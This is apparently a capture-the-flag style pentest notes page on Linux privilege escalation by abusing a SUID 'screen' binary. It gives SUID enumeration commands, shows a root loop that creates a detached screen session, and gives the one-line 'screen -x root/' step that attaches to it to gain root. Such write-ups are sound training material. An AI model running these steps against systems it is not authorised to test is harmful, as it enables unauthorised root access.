---
title: "SUID screen Abuse | Linux Privilege Escalation"
description: >-
  SUID (screen) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: id-card
layout:
  title:
    visible: true
---

# SUID screen

## What It Is

SUID binaries execute with the privileges of their owner, often root. A vulnerable, outdated, or overly flexible SUID binary can read protected files, spawn a privileged shell, or execute attacker-controlled code. This specific page focuses on **SUID (screen)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
find / -perm -4000 -type f 2>/dev/null
```

## Examples
#### SUID Binary Identification

We will look for files with the SUID bit enabled on the system using the following command:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (930).png" alt=""><figcaption></figcaption></figure>

#### Screen Process Analysis

To review the processes related to Screen in progress, we use the following command:

```bash
ps -aux | grep "screen"
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (931).png" alt=""><figcaption></figcaption></figure></div>

We find the following process under way:

{% code overflow="wrap" %}
```bash
/bin/sh -c while true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root /;; done
```
{% endcode %}

The above process shows that Screen is configured to create a root session if the `/var/run/screen/S-root/` folder is empty. With this configuration, we can use Screen to get root access.

```bash
screen -x root/
```

### Flag root.txt :)

After accessing Screen as root, you now have admin privileges.

<figure><img src="../../.gitbook/assets/image (932).png" alt=""><figcaption></figcaption></figure>
